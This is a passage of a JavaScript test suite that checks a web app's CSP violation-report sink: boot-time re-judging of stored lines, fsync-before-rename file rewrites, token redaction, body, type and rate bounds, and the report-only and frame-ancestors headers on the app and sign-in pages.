      // tick), NO rejudge() call; the one thing added: publicDir = this suite's build (the fast tier runs no npm run build)
      const SRV0 = readRepo('server.js'), sinkAt = SRV0.split('\n').filter((l) => l.startsWith('const cspReports = require('));
      ok(sinkAt.length === 1 && SRV0.split("require('./src/server/csp-reports.js').create(").length === 2 && gateOf(/^const userTodos = new UserTodoManager\(/m.test(SRV0)) && !/\.rejudge\(/.test(SRV0), 'server.js makes the sink ONCE — the one boot call — and its For-you store at the top level after it; no other call starts the re-judge', sinkAt);
      const asServer = async (mod, home) => {
        const told = [], app = express(), log = { log: (x) => told.push(String(x)), warn: (x) => told.push(String(x)) };
        const req = (m) => (m === './src/server/csp-reports.js' ? { ...mod, create: (o) => mod.create({ ...o, publicDir: PUB }) } : require(m));
        const env = process.env.VIBESPACE_CSP_REPORTS_FILE; delete process.env.VIBESPACE_CSP_REPORTS_FILE;
        let made;
        try { made = new Function('app', 'require', 'path', '__dirname', 'console', 'UserTodoManager', `${sinkAt[0]}\nconst userTodos = new UserTodoManager({ dataDir: path.join(__dirname, 'data'), expirySweepMs: 0 });\nreturn { sink: cspReports, store: userTodos };`)(app, req, path, home, log, UserTodoManager); }
        finally { if (env !== undefined) process.env.VIBESPACE_CSP_REPORTS_FILE = env; }
        const srv = await new Promise((r) => { const x = app.listen(0, '127.0.0.1', () => r(x)); });
        return { ...made, told, home, port: srv.address().port, close: () => { made.store.stop(); return new Promise((c) => srv.close(c)); } };
      };
      /** The hub's state after a boot over that data/ → '' or what is wrong, by name. */
      const bootFault = (H) => {
        const now = linesOf(path.join(H.home, 'data', SINK.FILE)), s = H.sink.summary(), n = H.told.filter((x) => /re-judged against/.test(x)).length, o = openOf(H.store), f = [];
        if (!(now[0] && now[0].kind === C.KIND_SANITIZER && !now[0].noticed && now[0].rejudged)) f.push(`the probe's line was NOT re-judged (${now[0] && now[0].kind || 'still the app page\'s'}${now[0] && now[0].noticed ? ', noticed' : ''})`);
        if (!now[1] || now[1].kind) f.push('the other line is not the app page\'s');
        if (o) f.push(`For you still holds ${o} notice(s) it filed`);
        if (s.app.lines !== 1 || s.sanitizer.lines !== 1) f.push(`Diagnostics: ${s.app.lines} on the app page / ${s.sanitizer.lines} the sanitizer's (want 1 / 1)`);
        if (n !== 1) f.push(`said ${n} time(s) (want once)`);
        return f.join('; ');
      };
      const tick = (ms) => new Promise((r) => setTimeout(r, ms));
      const seen = async (done, ms) => { const t0 = Date.now(); while (!done() && Date.now() - t0 < ms) await tick(5); return Date.now() - t0; };
      const until = (H, ms) => seen(() => H.sink.stats().rejudged, ms);
      const srcK = readRepo('src/server/csp-reports.js'), TRIG = ['  if (stale.length) setImmediate(rejudge);\n', '      rejudge(); // a hub that met the bug'];
      ok(verdictOf(TRIG.every((t) => srcK.split(t).length === 2)), 'the mutant\'s anchors: the re-judge\'s two triggers in the sink, the boot\'s setImmediate and the report\'s call');
      const NB = load(path.join(REPO, 'src/server/csp-reports.js'), editAnchor(editAnchor(srcK, TRIG[0], '', "src/server/csp-reports.js"), TRIG[1], '      // cut', "src/server/csp-reports.js"));
      const [H1, HM] = await Promise.all([asServer(SINK, UH), asServer(NB, homes.mutant)]);
      const took = await until(H1, 3000); await tick(Math.max(25, took)); // the mutant has had twice what the real boot took
      const f1 = bootFault(H1), fm = bootFault(HM);
      ok(!f1, 'THE UPGRADE\'S FIRST BOOT, as server.js boots (its own sink line, NO rejudge() call): the probe\'s line re-judged the sanitizer\'s (`rejudged`, no `noticed`), its For-you notice CLOSED, Diagnostics\' «on the app page» down by it and the sanitizer\'s up; the other line stays the app page\'s; said once', f1);
      ok(gateOf(/NOT re-judged/.test(fm)) && verdictOf(/For you still holds 1/.test(fm)), `MUTANT (both triggers cut — the boot's setImmediate and the report's call) ⇒ RED by name: «${fm}»`, fm);
      await HM.close();
      await post(H1, PROBE);
      ok(linesOf(FU).length === 2 && openOf(H1.store) === 0, 'the same probe again ⇒ the sanitizer\'s, a duplicate: no line, no notice', { lines: linesOf(FU), open: openOf(H1.store) });
      await H1.close();
      const H2 = await asServer(SINK, UH);
      await tick(Math.max(25, took));
      ok(!H2.sink.stats().rejudged && !H2.told.some((x) => /re-judged/.test(x)) && H2.sink.summary().sanitizer.lines === 1 && H2.sink.summary().app.lines === 1, 'the NEXT boot: nothing to re-judge, nothing said (said ONCE)', { told: H2.told, stats: H2.sink.stats() });
      await post(H2, handler(LABEL, mSame, from('/mermaid.js', VM)));
      ok(openOf(H2.store) === 1, 'the pair is free again: a real app-page report (mermaid.js\'s parse line, another column) files its notice', openOf(H2.store));
      await H2.close();
      // NO FOR-YOU STORE AT BOOT (r3): a getter that answers null and one that throws (server.js's const read before it is
      // set) are one fact — nothing rewritten (a line rewritten then could never close its notice); once the store answers
      // the re-judge runs by itself: null ⇒ the boot's retry (no report), a throw ⇒ the next report (its retry a minute off).
      // Judged by EVENTS, never a fixed delay (r4): the getter's asks (the boot's, a retry's) and the mutant's rewrite
      const lateBoot = async (mod, home, first, o = {}) => {
        const told = [], st = new UserTodoManager({ dataDir: path.join(home, 'data'), expirySweepMs: 0 }); let up = false, asked = 0;
        const H = await hub({ dir: path.join(home, 'data'), sinkModule: mod, publicDir: PUB, getUserTodos: () => (asked++, up ? st : first(st)), log: { log: (x) => told.push(String(x)), warn: (x) => told.push(String(x)) }, ...o });
        return { ...H, store: st, told, home, asked: () => asked, up: () => { up = true; }, close: () => { st.stop(); return H.close(); } };
      };
      const early = (H) => { const l = linesOf(path.join(H.home, 'data', SINK.FILE))[0], n = openOf(H.store); return [l && (l.kind || !l.noticed) ? 'the probe\'s line was rewritten with no store to close its notice' : '', n !== 1 ? `For you holds ${n} (want its 1 open)` : '', H.told.length ? `said «${H.told.join(' | ')}»` : ''].filter(Boolean).join('; '); };
      const NUL = () => null, THROW = () => { throw new ReferenceError("Cannot access 'userTodos' before initialization"); };
      const ANCHOR = 'const todos = storeUp();';
      ok(srcK.split(ANCHOR).length === 2, 'the mutant\'s anchor: the re-judge asks whether the For-you store is up');
      const MN = load(path.join(REPO, 'src/server/csp-reports.js'), editAnchor(srcK, ANCHOR, 'const todos = storeUp() || { idsWhere: () => [], setStatusMany: () => ({ changed: [] }) };', "src/server/csp-reports.js"));
      const [HN, HT, HX] = await Promise.all([lateBoot(SINK, homes.null, NUL, { retryMs: 20 }), lateBoot(SINK, homes.throw, THROW, { retryMs: 60e3 }), lateBoot(MN, homes.mutnull, NUL, { retryMs: 20 })]);
      const [, , tX] = await Promise.all([seen(() => HN.asked() >= 2, 3000), seen(() => HT.asked() >= 1, 3000), until(HX, 3000)]); // null: the boot's ask and a retry's; a throw: the boot's; the mutant: its rewrite — the store still not up
      const eN = early(HN), eT = early(HT), eX = early(HX);
      ok(!eN && !eT && !HN.sink.stats().rejudged && !HT.sink.stats().rejudged && HN.asked() >= 2 && HT.asked() >= 1, 'NO STORE AT BOOT — a getter that answers null (asked at the boot and again by its retry), one that throws (asked at the boot): nothing rewritten, the notice still open, nothing said', { eN, eT, asked: [HN.asked(), HT.asked()] });
      HN.up(); HT.up(); HX.up();
      await post(HT, PROBE);
      await Promise.all([until(HN, 3000), until(HT, 3000)]); await tick(25);
      const fN = bootFault(HN), fT = bootFault(HT), fX = bootFault(HX);
      ok(!fN && !fT, 'the store answers ⇒ the re-judge runs by itself (null: the boot\'s retry, no report; a throw: the next report) — the line the sanitizer\'s, its notice CLOSED, said once', { fN, fT });
      ok(gateOf(/rewritten with no store/.test(eX)) && verdictOf(/For you still holds 1/.test(fX)), `MUTANT (a store not up taken as an empty one — r2's null; judged once its rewrite is seen, ${HX.sink.stats().rejudged ? `at ${tX} ms` : `NOT in ${tX} ms`}) ⇒ RED by name: «${eX}», and once the store answers «${fX}»`, { eX, fX });
      await Promise.all([HN.close(), HT.close(), HX.close()]);
      // THE LINES FIRST, THE NOTICE LAST (r3): a file that cannot be rewritten (its temp name taken) closes nothing — its
      // line still the app page's, its notice open, a warning; the next boot (the way clear) does both
      const JAM = path.join(homes.stuck, 'data', SINK.FILE + '.rejudge'); fs.mkdirSync(JAM);
      const HS = await lateBoot(SINK, homes.stuck, (st) => st);
      const rS = await HS.sink.rejudge(); // the boot's own run (one per boot)
      const eS = early(HS).replace(/(^|; )said «.*»$/, ''); // its warning is the point
      ok(rS.lines === 0 && rS.closed === 0 && !eS && verdictOf(HS.told.some((x) => /was not re-judged/.test(x))), 'a file that cannot be rewritten ⇒ its notice NOT closed (the line still says the app page\'s), a warning', { rS, eS, told: HS.told });
      await HS.close(); fs.rmdirSync(JAM);
      const HS2 = await lateBoot(SINK, homes.stuck, (st) => st);
      await until(HS2, 3000);
      ok(!bootFault(HS2), 'the next boot, the way clear ⇒ the line re-judged, its notice closed, said once', bootFault(HS2));
      await HS2.close();
      // B-574d (lane nl-journals): THE REWRITE IS ON DISK BEFORE ITS NAME POINTS AT IT — every call on a `.rejudge` temp of that
      // home, in order; a PLACED answer of its sync (an errno name), never a mount
      const tracedRe = async (home, fn, { sync = null, rename = null } = {}) => {
        const D = path.join(home, 'data') + path.sep, isTmp = (p0) => String(p0).startsWith(D) && String(p0).endsWith('.rejudge');
        const o = { openSync: fs.openSync, fsyncSync: fs.fsyncSync, closeSync: fs.closeSync, renameSync: fs.renameSync }, log = [];
        let tfd = null;
        fs.openSync = function (p0, ...a) { const fd = o.openSync.call(this, p0, ...a); if (isTmp(p0)) { tfd = fd; log.push('open'); } return fd; };
        fs.fsyncSync = function (fd, ...a) { if (fd === tfd) { log.push('sync'); if (sync) throw Object.assign(new Error(`${sync}: a placed answer of the sync`), { code: sync }); } return o.fsyncSync.call(this, fd, ...a); };
        fs.closeSync = function (fd, ...a) { if (fd === tfd) { log.push('close'); tfd = null; } return o.closeSync.call(this, fd, ...a); };
        fs.renameSync = function (a0, b0, ...a) { if (isTmp(a0)) { log.push('rename'); if (rename) throw Object.assign(new Error(`${rename}: a placed answer of the rename`), { code: rename }); } return o.renameSync.call(this, a0, b0, ...a); };
        try { return { ...(await fn()), calls: log.join(' ') }; } finally { Object.assign(fs, o); }
      };
      const bootRe = (mod, home) => async () => { const H = await lateBoot(mod, home, (st) => st); const r = await H.sink.rejudge(); return { H, r }; };
      const FS0 = path.join(homes.synced, 'data', SINK.FILE);
      const s1 = await tracedRe(homes.synced, bootRe(SINK, homes.synced));
      const fs1 = bootFault(s1.H);
      ok(!fs1 && s1.r.lines === 1 && s1.calls === 'open sync close rename' && !fs.existsSync(FS0 + '.rejudge'), 'B-574d the re-judge\'s rewrite: its temp written, SYNCED, closed, THEN renamed over the lines — on disk before the notice it filed is closed', { calls: s1.calls, r: s1.r, fault: fs1 });
      await s1.H.close();
      const FF = path.join(homes.syncfail, 'data', SINK.FILE), before = fs.readFileSync(FF, 'utf8');
      const s2 = await tracedRe(homes.syncfail, bootRe(SINK, homes.syncfail), { sync: 'EIO' });
      ok(s2.r.lines === 0 && s2.r.closed === 0 && s2.calls === 'open sync close' && fs.readFileSync(FF, 'utf8') === before && !fs.existsSync(FF + '.rejudge') && openOf(s2.H.store) === 1 && verdictOf(s2.H.told.some((x) => /was not re-judged — EIO/.test(x))),
        'B-574d a sync that FAILS (a placed EIO) is a failed rewrite: no rename, the old lines stand, the temp removed, its notice NOT closed, said', { calls: s2.calls, r: s2.r, told: s2.H.told });
      await s2.H.close();
      const FN = path.join(homes.nosync, 'data', SINK.FILE); fs.copyFileSync(FN, FN + '.1');   // the same lines in the rotated generation too: TWO rewrites
      const s3 = await tracedRe(homes.nosync, bootRe(SINK, homes.nosync), { sync: 'EINVAL' });
      const nos = s3.H.told.filter((x) => /does not do a sync \(EINVAL\)/.test(x)), rej = (f) => linesOf(f).some((l) => l.kind === C.KIND_SANITIZER && l.rejudged);
      ok(s3.calls === 'open sync close rename open sync close rename' && gateOf(rej(FN)) && gateOf(rej(FN + '.1')) && nos.length === 1 && !nos[0].includes(path.sep + 'data'),
        'B-574d a file system that does no sync at all (a placed EINVAL) LANDS both rewrites — said ONCE, no path in the words', { calls: s3.calls, said: nos, told: s3.H.told });
      await s3.H.close();
      const REL_AT = "        try { FC.renameSynced(f + '.rejudge', f, out.join('\\n'), { mode: 0o600, where: '[csp] the re-judged report lines', say: sayNoSync }); for (const l of was) if (raws.has(l)) landed.add(l); }";
      const REL = load(path.join(REPO, 'src/server/csp-reports.js'), editAnchor(srcK, REL_AT, "        try { fs.writeFileSync(f + '.rejudge', out.join('\\n'), { mode: 0o600 }); fs.renameSync(f + '.rejudge', f); for (const l of was) if (raws.has(l)) landed.add(l); }", 'src/server/csp-reports.js'));   // stale-pins: kept (the release's rewrite — this red control's own text)
      const s4 = await tracedRe(homes.release, bootRe(REL, homes.release));
      ok(s4.r.lines === 1 && !/sync/.test(s4.calls) && verdictOf(/rename/.test(s4.calls)), 'RED B-574d the release\'s rewrite: renamed over the lines with NO sync of its temp — a power cut can leave the name over no bytes after the notice closed', { calls: s4.calls, r: s4.r });
      await s4.H.close();
      // r4828: a RENAME that fails leaves NO temp (the door removes it, r4938 — its red is the door's, in test-fd-close-census ⑥) — and THE BOUND: one rewrite a process
      const FR = path.join(homes.renfail, 'data', SINK.FILE), beforeR = fs.readFileSync(FR, 'utf8');
      const s5 = await tracedRe(homes.renfail, bootRe(SINK, homes.renfail), { rename: 'EIO' });
      ok(s5.r.lines === 0 && s5.r.closed === 0 && s5.calls === 'open sync close rename' && fs.readFileSync(FR, 'utf8') === beforeR && !fs.existsSync(FR + '.rejudge') && openOf(s5.H.store) === 1 && verdictOf(s5.H.told.some((x) => /was not re-judged — EIO/.test(x))),
        'r4828 a RENAME that fails (a placed EIO) is a failed rewrite with NO temp left: the old lines whole, its notice open, said', { calls: s5.calls, r: s5.r, told: s5.H.told });
      await s5.H.close();
      const boundOf = (mod, home) => async () => { const H = await lateBoot(mod, home, (st) => st); const r = await H.sink.rejudge(), again = await H.sink.rejudge(); const posted = (await post(H, PROBE)).status; const third = await H.sink.rejudge(); return { H, r, posted, same: again === r && third === r }; };
      const s7 = await tracedRe(homes.bound, boundOf(SINK, homes.bound));
      ok(s7.r.lines === 1 && gateOf(s7.same) && s7.posted === 204 && s7.calls === 'open sync close rename', 'r4828 THE BOUND of the re-judge\'s synchronous rewrite on the hub\'s loop: ONCE A PROCESS — a second ask and a report\'s ask after it answer the same run; ONE rewrite (at most two files; only a hub that met the bug)', { calls: s7.calls, r: s7.r, same: s7.same });
      await s7.H.close();
      // …where the bound MATTERS: after a FAILED rewrite (a placed rename EIO — its lines still stale), a second ask and a report's ask
      // answer the same run: no second synchronous fsync on a failing folder (the next BOOT tries again). RED: the run reset — every ask a new rewrite
      const s8 = await tracedRe(homes.boundfail, boundOf(SINK, homes.boundfail), { rename: 'EIO' });
      ok(s8.r.lines === 0 && gateOf(s8.same) && s8.posted === 204 && s8.calls === 'open sync close rename', 'r4828 THE BOUND after a FAILED rewrite: ONE attempt a process — a second ask and a report\'s ask answer the same run, no second fsync on the failing folder (the next boot tries again)', { calls: s8.calls, r: s8.r, posted: s8.posted });
      await s8.H.close();
      const RB = load(path.join(REPO, 'src/server/csp-reports.js'), editAnchor(srcK, '    if (rejudging) return rejudging;\n', '', 'src/server/csp-reports.js'));
      const s9 = await tracedRe(homes.boundred, boundOf(RB, homes.boundred), { rename: 'EIO' });
      ok((s9.calls.match(/rename/g) || []).length >= 2, 'RED r4828: the re-judge without its once (the run reset at every ask) — a failed rewrite is tried again at the next ask and at a report, a synchronous fsync each time', { calls: s9.calls });
      await s9.H.close();
      // B-574d (主开发 r15081): THE QUEUE SETTLES BEFORE THE REWRITE — a report's line in flight at the re-judge. The thread's append is PLACED
      // at the worst moment: between the rewrite's read and its rename, where the bytes land in the file about to be replaced
      const inFlight = async (mod, home) => {
        const w = placedWriter(), H = await lateBoot(mod, home, NUL, { retryMs: 60e3, writer: w, answerMs: 20 }), F = path.join(home, 'data', SINK.FILE), ren = fs.renameSync;
        await post(H, report({ 'effective-directive': 'worker-src', 'blocked-uri': 'https://late.example.net/w.js' }));   // its 204 at the bound: the line is owed
        const owed = linesOf(F).some((l) => l.directive === 'worker-src'); w.hold = false; H.up();
        fs.renameSync = function (a0, ...r) { if (String(a0) === F + '.rejudge') w.land(); return ren.call(this, a0, ...r); };
        let r; try { r = await H.sink.rejudge(); } finally { fs.renameSync = ren; }
        w.land(); const now = linesOf(F); await H.close();
        return { owed, lines: r.lines, rejudged: now.filter((l) => l.rejudged).length, late: now.filter((l) => l.directive === 'worker-src').length };
      };
      const st1 = await inFlight(SINK, homes.settle);
      ok(!st1.owed && st1.lines === 1 && st1.rejudged === 1 && st1.late === 1, 'B-574d a report\'s line queued when the re-judge runs: the queue settles first, the rewrite carries the line, once', st1);
      const NS = load(path.join(REPO, 'src/server/csp-reports.js'), editAnchor(editAnchor(srcK, 'for (let i = 0; i < 16 && jr.pending().length; i++) if (!(await jr.whenWritten())) break;', '', 'src/server/csp-reports.js'), '      if (jr.pending().length) {', '      if (false) {', 'src/server/csp-reports.js'));
      const st2 = await inFlight(NS, homes.settlered);
      ok(st2.rejudged === 1 && st2.late === 0, 'RED B-574d (a copy that rewrites without waiting): the line lands in the file the rewrite replaces — lost', st2);
    }
  }
}

// ── ③b A TOKEN IN A PATH SEGMENT (B-a35f, q-043 verify L4) ──
console.log('③b a token in a kept path segment lands as <token> — the stored line and the For-you notice');
{
  const DT = path.join(ROOT, 'token', 'data'); fs.mkdirSync(DT, { recursive: true });
  const H = await hub({ dir: DT });
  const TOK = ['Zq', '9x'.repeat(15)].join('');   // 32 characters of [A-Za-z0-9_-], built at run time (the secret scan)
  const r = await post(H, report({ 'blocked-uri': `https://share.example.net/share/${TOK}/x?k=1` }));
  const ln = linesOf(path.join(DT, SINK.FILE));
  ok(r.status === 204 && ln.length === 1 && ln[0].blocked === 'https://share.example.net/share/<token>/x' && H.added.length === 1 && gateOf(H.added[0].text.includes('https://share.example.net/share/<token>/x')) && H.added[0].i18n.text.params.blocked === 'https://share.example.net/share/<token>/x',
    'a blocked URL /share/<32 characters>/x ⇒ the stored line and the For-you notice (its text and its words) hold `<token>`', { line: ln[0], notice: H.added[0] && H.added[0].text });
  ok(!fs.readFileSync(path.join(DT, SINK.FILE), 'utf8').includes(TOK) && !JSON.stringify(H.added).includes(TOK), 'the token is nowhere — not data/csp-reports.jsonl, not the notice\'s text, detail or words');
  await H.close();
}

// ── ④ BOUNDS ──
console.log('④ bounds — body, type, pace, rotation, the day\'s notices');
{
  const D = path.join(ROOT, 'two', 'data'); fs.mkdirSync(D, { recursive: true });
  const F = path.join(D, SINK.FILE);
  const H = await hub({ dir: D, fileMax: 900, noticesPerDay: 3 });
  const big = Buffer.alloc(10 * 1024 * 1024, 0x20); big.write(JSON.stringify(report()));
  const r10 = await post(H, null, { raw: big });
  ok(r10.status === 413 && linesOf(F).length === 0, 'a 10 MB body ⇒ 413, nothing lands', { status: r10.status, error: r10.error });
  const chunked = await new Promise((resolve) => {   // no content-length: the reader stops at 32 KB
    const r = http.request({ host: '127.0.0.1', port: H.port, path: C.REPORT_PATH, method: 'POST', headers: { 'content-type': 'application/csp-report', 'transfer-encoding': 'chunked' } }, (x) => { x.resume(); x.on('end', () => resolve(x.statusCode)); });
    r.on('error', () => resolve(0));
    for (let i = 0; i < 40; i++) r.write(Buffer.alloc(1024, 0x20)); r.end();
  });
  ok(chunked === 413 && linesOf(F).length === 0, 'a chunked body past 32 KB ⇒ 413 (never buffered past the bound)', chunked);
  const t = await post(H, report(), { type: 'text/plain' });
  ok(t.status === 415 && linesOf(F).length === 0, 'not a report content type (text/plain — what a page on another site could send without a preflight) ⇒ 415', t.status);
  const rapi = await post(H, [{ type: 'csp-violation', body: { effectiveDirective: 'worker-src', blockedURL: 'blob', documentURL: 'http://h/' } }], { type: 'application/reports+json' });
  ok(rapi.status === 204 && verdictOf(linesOf(F).some((l) => l.directive === 'worker-src')), 'application/reports+json lands too', rapi.status);
  for (let i = 0; i < 6; i++) await post(H, report({ 'blocked-uri': `https://h${i}.example.net/x` }));
  ok(H.added.length === 3 && H.sink.stats().held >= 3, '≤ noticesPerDay new pairs file a notice; the rest are lines (they file on a later day)', { notices: H.added.length, stats: H.sink.stats() });
  ok(gateOf(fs.existsSync(F + '.1')) && fs.statSync(F).size <= 900, 'past the cap the file rotates to .1 (one generation kept)', { rotated: fs.existsSync(F + '.1'), size: fs.statSync(F).size });
  const sm = H.sink.summary();
  ok(sm.app.lines + sm.frames.lines === linesOf(F).length + linesOf(F + '.1').length, 'the count of lines on disk follows the rotation (this file + its .1 — what a restart reads back)', { sm, cur: linesOf(F).length, old: linesOf(F + '.1').length });
  // THE PACE ON ITS OWN CLOCK (int403 — B-d24c's tenth: the .402 release mirror's fast attempt 1 was red here, received 64 / written 64 /
  // paced 0, on a runner that was not slow: the burst ran across a minute's edge of the wall clock, and the sink counts in FIXED
  // minutes — Math.floor(now() / 60 s) — so 64 posts in two minutes pace none). The sink takes `now`; the burst gets an instant in the
  // middle of one minute, so it sits in one bucket by construction. The edge itself is said by the leg after these.
  const T3 = Date.UTC(2026, 0, 1, 12, 0, 30);
  const H3 = await hub({ dir: path.join(ROOT, 'pace', 'data'), now: () => T3 });
  const st = []; for (let i = 0; i < 64; i++) st.push((await post(H3, report({ 'blocked-uri': `https://n${i}.example.net/x` }))).status);
  ok(gateOf(st.slice(0, 60).every((x) => x === 204)) && gateOf(st.slice(60).every((x) => x === 429)) && H3.sink.stats().paced === 4, 'the 61st post a minute from one address that would ADD a line ⇒ 429 (counted, not logged)', { st: st.slice(55), stats: H3.sink.stats() });
  const rep = []; for (let i = 0; i < 100; i++) rep.push((await post(H3, report({ 'blocked-uri': 'https://n0.example.net/x' }))).status);
  ok(gateOf(rep.every((x) => x === 204)) && H3.sink.stats().paced === 4, 'a REPEAT is never paced (it writes nothing) — a burst of repeats cannot hide the next new report', { codes: [...new Set(rep)], stats: H3.sink.stats() });
  await H3.close();
  // THE BUCKET'S TRUTH: a FIXED minute — a burst across a minute's edge is counted in two, 32 + 32 new posts from one address pace none
  // (by design: the window is the clock's minute, not the last 60 s)
  let T4 = Date.UTC(2026, 0, 1, 12, 0, 59, 500);
  const H4 = await hub({ dir: path.join(ROOT, 'pace-edge', 'data'), now: () => T4 });
  const ed = []; for (let i = 0; i < 64; i++) { if (i === 32) T4 += 1000; ed.push((await post(H4, report({ 'blocked-uri': `https://e${i}.example.net/x` }))).status); }
  ok(gateOf(ed.every((x) => x === 204)) && H4.sink.stats().paced === 0, 'the pace is the clock\'s FIXED minute: 64 new posts from one address across a minute\'s edge (32 + 32) pace none — each minute counts its own', { codes: [...new Set(ed)], stats: H4.sink.stats() });
  await H4.close();
  ok(SINK.BODY_MAX === 32 * 1024 && SINK.FILE_MAX === 1024 * 1024 && SINK.PACE_PER_MIN === 60, 'the bounds are 32 KB a body, 1 MB a file, 60 a minute an address');
  await H.close();
}

// ── ⑤ THE APP PAGE ──
console.log('⑤ the app page — server.js\'s own index route and sink line, verbatim');
const SRV = readRepo('server.js');
const sinkLine = SRV.split('\n').find((l) => l.startsWith('const cspReports = require('));
const i0 = SRV.indexOf("app.get(['/', '/index.html'], (req, res, next) => {"), i1 = SRV.indexOf('\n});\n', i0) + 5;
const indexRoute = i0 >= 0 ? SRV.slice(i0, i1) : '';
ok(!!sinkLine && gateOf(/file: process\.env\.VIBESPACE_CSP_REPORTS_FILE/.test(sinkLine)) && verdictOf(/cspReports\.register\(app\)/.test(sinkLine)), 'server.js makes the sink with VIBESPACE_CSP_REPORTS_FILE and registers its route', sinkLine);
ok(verdictOf(/res\.set\(\.\.\.cspReports\.header\(\)\)/.test(indexRoute)), 'the index route sets the sink\'s header');
{
  const at = (needle) => SRV.indexOf(needle);
  ok(at('app.use(auth.middleware());') < at(sinkLine) && at(sinkLine) < at('const jsonBody = express.json('), 'the sink mounts AFTER the gate (its door is the gate\'s) and BEFORE the json body parser (it reads its own 32 KB)');
}
async function appPage({ env = null, route = indexRoute } = {}) {
  const dir = path.join(ROOT, 'srv-' + Math.random().toString(16).slice(2)); fs.mkdirSync(path.join(dir, 'public'), { recursive: true });
  fs.writeFileSync(path.join(dir, 'public', 'index.html'), '<!doctype html><html><head><link rel="stylesheet" href="/style.css"></head><body><script src="/bundle.js"></script></body></html>');
  fs.writeFileSync(path.join(dir, 'public', 'style.css'), ''); fs.writeFileSync(path.join(dir, 'public', 'bundle.js'), '');
  const app = express();
  const req = (m) => require(m.startsWith('./') ? path.join(REPO, m) : m);
  const prev = process.env.VIBESPACE_CSP_REPORTS_FILE;
  if (env) process.env.VIBESPACE_CSP_REPORTS_FILE = env; else delete process.env.VIBESPACE_CSP_REPORTS_FILE;
  try { new Function('app', 'require', 'path', 'fs', '__dirname', 'userTodos', 'console', `${sinkLine}\n${route}\nreturn cspReports;`)(app, req, path, fs, dir, null, { log() { }, warn() { } }); }
  finally { if (prev === undefined) delete process.env.VIBESPACE_CSP_REPORTS_FILE; else process.env.VIBESPACE_CSP_REPORTS_FILE = prev; }
  const srv = await new Promise((r) => { const s = app.listen(0, '127.0.0.1', () => r(s)); });
  return { dir, port: srv.address().port, close: () => new Promise((c) => srv.close(c)) };
}
const get = (port, p) => new Promise((resolve) => http.get({ host: '127.0.0.1', port, path: p, headers: { accept: 'text/html' } }, (x) => { let d = ''; x.on('data', (c) => { d += c; }); x.on('end', () => resolve({ status: x.statusCode, headers: x.headers, text: d })); }).on('error', (e) => resolve({ status: 0, error: e.code })));
/** The enforcing-header verdict for one response: null = the report-only header with every pin, and the enforcing one carrying the
 *  frame rule ALONE (B-9d93 F2: no framer but this origin) — the enforcing header with anything more, or without the frame rule, is red. */
const pageVerdict = (headers, M = C) => (headers['content-security-policy'] !== "frame-ancestors 'self'" ? (headers['content-security-policy'] ? `the ENFORCING header carries more than the frame rule («${headers['content-security-policy'].slice(0, 60)}»)` : 'the enforcing frame rule is NOT sent (any site may frame the page)') : !headers[M.HEADER.toLowerCase()] ? `no ${M.HEADER}` : M.HEADER !== 'Content-Security-Policy-Report-Only' ? `${M.HEADER} is not the report-only header` : (pinFails(headers[M.HEADER.toLowerCase()]).join('; ') || null));
{
  const P = await appPage();
  for (const p of ['/', '/index.html']) {
    const r = await get(P.port, p);
    ok(r.status === 200 && pageVerdict(r.headers) === null && verdictOf(/bundle\.js\?v=/.test(r.text)), `GET ${p}: Content-Security-Policy-Report-Only with every pin; the enforcing header carries frame-ancestors 'self' alone (B-9d93 F2)`, { status: r.status, verdict: pageVerdict(r.headers) });
  }
  const r = await post({ port: P.port }, report());
  ok(r.status === 204 && linesOf(path.join(P.dir, 'data', SINK.FILE)).length === 1, 'a report to that hub lands in ITS data/csp-reports.jsonl', r.status);
  await P.close();
  const ENVF = path.join(ROOT, 'env-file', 'reports.jsonl');
  const Q = await appPage({ env: ENVF });
  await post({ port: Q.port }, report());
  ok(linesOf(ENVF).length === 1 && !fs.existsSync(path.join(Q.dir, 'data', SINK.FILE)), 'VIBESPACE_CSP_REPORTS_FILE set ⇒ the hub writes THERE (the chrome suites\' one file), not data/', { env: linesOf(ENVF).length });
  await Q.close();
  // MUTANT: the header renamed to the enforcing one
  const M = load(path.join(REPO, 'src/app-csp.js'), readRepo('src/app-csp.js').replace("const HEADER = 'Content-Security-Policy-Report-Only';", "const HEADER = 'Content-Security-Policy';"));
  const v = pageVerdict({ [M.HEADER.toLowerCase()]: M.appPolicy(), 'content-security-policy': M.appPolicy() }, M);
  ok(gateOf(v) && verdictOf(/ENFORCING/.test(v)), 'MUTANT (the header renamed to Content-Security-Policy) ⇒ RED: the enforcing header is sent', v);
  // B-9d93 F2's RED: the release's index route (no enforced frame rule) — any site may frame the app page
  const FRAME_LINE = "    res.set(...require('./src/app-csp.js').FRAMED_HERE); // B-9d93 (主开发 r11764 F2): …but its frame-ancestors is ENFORCED, alone — no framer but this origin\n";
  const Rel = await appPage({ route: anchored(indexRoute, FRAME_LINE, '', 'F2 frame line') });
  const rr = await get(Rel.port, '/'); await Rel.close();
  ok(rr.status === 200 && pageVerdict(rr.headers) === 'the enforcing frame rule is NOT sent (any site may frame the page)', 'RED CONTROL (the release\'s index route, without the line): the enforcing frame rule is NOT sent — the verdict above goes red', pageVerdict(rr.headers));
}
{
  const dir = path.join(ROOT, 'auth'); fs.mkdirSync(dir, { recursive: true });
  const auth = new Auth(dir, {}); auth.setPassword('pw-csp-77');
  const app = express(); app.use(auth.middleware()); auth.registerRoutes(app); app.post('/api/csp-report', (req, res) => res.status(204).end());
  const srv = await new Promise((r) => { const s = app.listen(0, '127.0.0.1', () => r(s)); });
  const port = srv.address().port;
  const r = await get(port, '/login'), r2 = await get(port, '/login');
  const pol = r.headers[C.HEADER.toLowerCase()] || '';
  const nonce = (/<script nonce="([^"]+)">/.exec(r.text) || [])[1];
  ok(r.status === 200 && r.headers['content-security-policy'] === "frame-ancestors 'self'" && !!nonce && gateOf(pol.includes(`'nonce-${nonce}'`)) && gateOf(/object-src 'none'/.test(pol)) && verdictOf(/report-uri \/api\/csp-report/.test(pol)), 'the sign-in page: report-only (its enforcing header the frame rule alone, B-9d93 F2), its one inline script carries this response\'s nonce (in the policy), object-src \'none\'', { pol, nonce });
  ok(nonce !== (/<script nonce="([^"]+)">/.exec(r2.text) || [])[1], 'a fresh nonce per response');
  const x = await post({ port }, report());
  const xs = await new Promise((resolve) => { const b = JSON.stringify(report()); const q = http.request({ host: '127.0.0.1', port, path: '/api/csp-report', method: 'POST', headers: { 'content-type': 'application/csp-report', 'content-length': Buffer.byteLength(b), origin: 'null', 'sec-fetch-site': 'cross-site' } }, (y) => { y.resume(); y.on('end', () => resolve(y.statusCode)); }); q.end(b); });
  const other = await post({ port }, {}, { type: 'application/json', p: '/api/other' });
